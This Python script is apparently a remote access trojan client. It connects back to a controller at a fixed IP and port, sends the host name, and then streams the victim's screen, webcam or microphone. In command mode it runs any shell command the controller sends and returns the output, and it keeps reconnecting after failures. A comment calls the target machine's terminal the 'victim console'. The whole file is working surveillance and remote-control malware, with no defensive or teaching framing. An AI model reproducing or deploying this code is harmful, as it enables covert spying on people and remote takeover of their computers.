import socket
import time
import threading
import logging
import struct
import subprocess
import platform
import io

import cv2
import numpy as np
from PIL import Image
import mss
import pyaudio

# ==================== CONFIG ====================
SERVER_IP   = "10.0.4.110"         # Your controller / server IP
SERVER_PORT = 5555
MODE        = "screen"             # Change to: "screen", "webcam", "audio", "command"

# Screen / webcam settings
JPEG_QUALITY   = 65                # 50–85 good balance quality vs bandwidth
SCREEN_FPS     = 8                 # desktop usually ok at 5–12 fps
WEBCAM_FPS     = 15
WEBCAM_RESIZE  = (1280, 720)

# Audio settings (must match server playback)
AUDIO_FORMAT   = pyaudio.paInt16
AUDIO_CHANNELS = 1
AUDIO_RATE     = 44100
AUDIO_CHUNK    = 4096              # ~93 ms latency at 44.1 kHz

# Logging (shows in victim console/terminal)
logging.basicConfig(level=logging.INFO, format='%(asctime)s | %(levelname)s | %(message)s')

# ==================== HELPERS ====================

def send_full(sock, data: bytes):
    length = len(data)
    sock.sendall(struct.pack('!I', length) + data)


def recv_full(sock, n: int) -> bytes:
    data = b''
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError("Socket closed during recv")
        data += chunk
    return data


# ==================== MODE IMPLEMENTATIONS ====================

def mode_screen(sock):
    with mss.mss() as sct:
        monitor = sct.monitors[1]  # primary monitor (change to 0 for full multi-monitor capture)
        while True:
            try:
                img = sct.grab(monitor)
                pil_img = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
                frame = cv2.cvtColor(np.array(pil_img), cv2.COLOR_RGB2BGR)
                _, jpeg = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), JPEG_QUALITY])
                send_full(sock, jpeg.tobytes())
                time.sleep(1.0 / SCREEN_FPS)
            except Exception as e:
                logging.error(f"Screen capture error: {e}")
                break


def mode_webcam(sock):
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        logging.error("Cannot open default webcam")
        return

    cap.set(cv2.CAP_PROP_FRAME_WIDTH, WEBCAM_RESIZE[0])
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, WEBCAM_RESIZE[1])

    while True:
        try:
            ret, frame = cap.read()
            if not ret:
                break
            _, jpeg = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), JPEG_QUALITY])
            send_full(sock, jpeg.tobytes())
            time.sleep(1.0 / WEBCAM_FPS)
        except Exception as e:
            logging.error(f"Webcam error: {e}")
            break
    cap.release()


def mode_audio(sock):
    p = pyaudio.PyAudio()
    stream = p.open(format=AUDIO_FORMAT,
                    channels=AUDIO_CHANNELS,
                    rate=AUDIO_RATE,
                    input=True,
                    frames_per_buffer=AUDIO_CHUNK)

    logging.info("Microphone streaming started")

    try:
        while True:
            data = stream.read(AUDIO_CHUNK, exception_on_overflow=False)
            send_full(sock, data)
    except Exception as e:
        logging.error(f"Audio stream error: {e}")
    finally:
        stream.stop_stream()
        stream.close()
        p.terminate()


def mode_command(sock):
    logging.warning("COMMAND MODE ACTIVE – can execute shell commands and show popups")

    while True:
        try:
            length_bytes = recv_full(sock, 4)
            length = struct.unpack('!I', length_bytes)[0]
            payload = recv_full(sock, length)
            cmd = payload.decode('utf-8', errors='ignore').strip()

            if not cmd:
                continue

            if cmd == "snapshot":
                # Send one fresh screenshot
                try:
                    with mss.mss() as sct:
                        monitor = sct.monitors[1]
                        img = sct.grab(monitor)
                        pil_img = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
                        frame = cv2.cvtColor(np.array(pil_img), cv2.COLOR_RGB2BGR)
                        _, jpeg = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), JPEG_QUALITY])
                        send_full(sock, jpeg.tobytes())
                        logging.info("Sent snapshot on request")
                except Exception as e:
                    logging.error(f"Snapshot request failed: {e}")
                continue

            if cmd.startswith("popup:"):
                message = cmd[6:].strip()
                try:
                    import tkinter as tk
                    from tkinter import messagebox
                    root = tk.Tk()
                    root.withdraw()           # hide main window
                    messagebox.showinfo("Message", message)
                    root.destroy()
                    output = "Pop-up displayed"
                except Exception as e:
                    output = f"Pop-up failed: {str(e)}"
            else:
                # Normal shell command
                logging.info(f"Executing: {cmd}")
                try:
                    if platform.system() == "Windows":
                        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
                    else:
                        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
                    output = (
                        f"stdout:\n{result.stdout}\n"
                        f"stderr:\n{result.stderr}\n"
                        f"return code: {result.returncode}"
                    )
                except subprocess.TimeoutExpired:
                    output = "Command timed out after 60 seconds"
                except Exception as e:
                    output = f"Execution error: {str(e)}"

            send_full(sock, output.encode('utf-8', errors='replace'))

        except Exception as e:
            logging.error(f"Command handling error: {e}")
            if "closed" in str(e).lower():
                break


# ==================== MAIN LOOP ====================

def main():
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.connect((SERVER_IP, SERVER_PORT))
            logging.info(f"Connected to controller {SERVER_IP}:{SERVER_PORT}")

            # Announce mode
            send_full(sock, MODE.encode('utf-8'))

            response = sock.recv(1024)
            if b"OK" not in response:
                logging.error("Server rejected mode")
                sock.close()
                time.sleep(4)
                continue

            # Send computer name / hostname
            hostname = platform.node() or "unknown-host"
            send_full(sock, hostname.encode('utf-8'))

            logging.info(f"Mode '{MODE}' accepted | Hostname sent: {hostname}")

            handlers = {
                "screen":   mode_screen,
                "webcam":   mode_webcam,
                "audio":    mode_audio,
                "command":  mode_command,
            }

            handler = handlers.get(MODE)
            if handler:
                handler(sock)
            else:
                logging.error(f"Unknown mode: {MODE}")

        except ConnectionError as e:
            logging.warning(f"Connection lost: {e}")
        except Exception as e:
            logging.error(f"Main loop error: {e}")

        try:
            sock.close()
        except:
            pass

        time.sleep(4)  # reconnect delay


if __name__ == "__main__":
    if MODE not in {"screen", "webcam", "audio", "command"}:
        print("ERROR: MODE must be one of: screen / webcam / audio / command")
    else:
        main()